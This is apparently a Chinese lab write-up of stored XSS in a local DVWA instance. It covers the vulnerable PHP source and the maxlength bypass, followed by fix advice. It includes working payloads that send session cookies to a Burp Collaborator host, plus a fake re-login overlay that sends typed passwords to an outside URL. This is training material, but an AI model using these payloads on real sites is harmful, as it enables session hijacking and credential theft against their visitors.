# DVWA XSS存储型 low

# 环境

http://127.0.0.1/dvwa/vulnerabilities/xss_s/
Security Level: low（小皮面板部署）

# 请求

POST 提交，Name 和 Message 两个字段都拼进留言并**存入数据库**：

```http
POST /dvwa/vulnerabilities/xss_s/ HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=xxx; security=low
Content-Type: application/x-www-form-urlencoded

txtName=test&mtxMessage=<payload>&btnSign=Sign+Guestbook
```

后端源码（Low）：

```php
$message = trim( $_POST[ 'mtxMessage' ] );
$name    = trim( $_POST[ 'txtName' ] );
$query   = "INSERT INTO guestbook ( comment, name ) VALUES ( '$message', '$name' );";
```

只做了 trim，**原样入库、原样回显**——没有转义、没有过滤。注意前端
textarea 有 `maxlength="50"` 字数限制，但这只是**客户端限制**：
F12 删掉 maxlength 属性，或直接用 Burp 改包提交，服务端不校验。

# Payload
```
<script>alert(1)</script>
#→ 留言存进 guestbook 表，每次刷新、每个访问者都弹，持久化验证
<script>alert(document.cookie)</script>
#→ 弹出 PHPSESSID=b37o...; security=low，会话凭据可见，且每个访问者都中招
<img src=x onerror="new Image().src='http://yacqz1vy40v1xdoykdtoeto5zw5ntjh8.oastify.com?c='+document.cookie">
#→ 这里使用bp的Collaborator模块充当服务器，持久化cookie窃取：留言入库后，任何访问者加载页面就把 cookie 发到 Collaborator
<script>
let img = new Image();
img.src = 'http://yacqz1vy40v1xdoykdtoeto5zw5ntjh8.oastify.com?c='+document.cookie;
</script>
#→ script 版外传，效果同上；payload 超 50 字，先删 maxlength 或用 Burp 发包
```
钓鱼表单
```
<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:#00000080;z-index:9999;">

  <meta charset="UTF-8">

  <div style="width:300px;margin:100px auto;padding:20px;background:#fff;border-radius:8px;">

    <h3>请重新登录</h3>

    <input id="u" placeholder="账号" style="width:100%;margin:8px 0;padding:6px;">

    <input id="p" type="password" placeholder="密码" style="width:100%;margin:8px 0;padding:6px;">

    <button onclick="send()" style="width:100%;padding:8px;background:#0066cc;color:white;border:none;">登录</button>

  </div>

</div>

<script>

  function send() {

    let user = document.getElementById('u').value;

    let pass = document.getElementById('p').value;

    // 改成你的 oastify 地址

    new Image().src = "https://xxx?u=" + encodeURIComponent(user) + "&p=" + encodeURIComponent(pass);

  }

</script>
#→ 半透明遮罩盖住整页 + 伪造"请重新登录"框，受害者输入的账密经图片请求外传，Collaborator 收到 GET /?u=admin&p=password
```

# 关键响应
```text
留言提交后：每次访问留言板页面自动弹窗（持久化）
alert(document.cookie) → PHPSESSID=b37oapk9i1q9mqv604ss8270vld; security=low

Burp Collaborator 面板：
DNS + HTTP 回连记录，HTTP 请求 ?c=kz3op1ujtju4jdo713dx243zjjgogz   ← PHPSESSID 值
钓鱼表单提交后：GET /?u=admin&p=password                          ← 账号密码明文
```

# 总结

- 存储型 XSS 与反射型的本质区别：**payload 存进了数据库**。不需要诱骗受害者点恶意链接——任何打开留言板的人都会中招，危害最大、波及面最广。
- 攻击升级点：cookie 可以"养"在留言里持续收割（持久化窃取），还可以注入完整 HTML（钓鱼表单覆盖整个页面）伪造登录框收账密。
- 前端 `maxlength="50"` 是客户端限制：F12 删属性或 Burp 改包即可绕过，**服务端不校验长度就是没有限制**。
- 外传通道：Burp Collaborator（或自建 HTTP/DNS 服务器）接收 `new Image().src` 发出的带参请求，cookie、账密全部明文可读。

# 修复建议

1. **输出编码（根本修复）**：留言和昵称回显前用 `htmlspecialchars(..., ENT_QUOTES, 'UTF-8')`，标签变纯文本——Impossible 关即此做法 + Anti-CSRF token。
2. **服务端校验长度**：不能依赖前端 maxlength，服务端对 name/message 做长度与内容白名单校验。
3. **HttpOnly**：会话 Cookie 加 HttpOnly，`document.cookie` 读不到，持久化窃取失效。
4. **CSP**：`script-src 'self'` 禁止内联脚本与外发图片请求（`img-src 'self'` 也能掐断外传通道）。
5. **模板引擎自动转义**：Twig/Vue/React 默认转义插值，消灭手写 echo 拼接。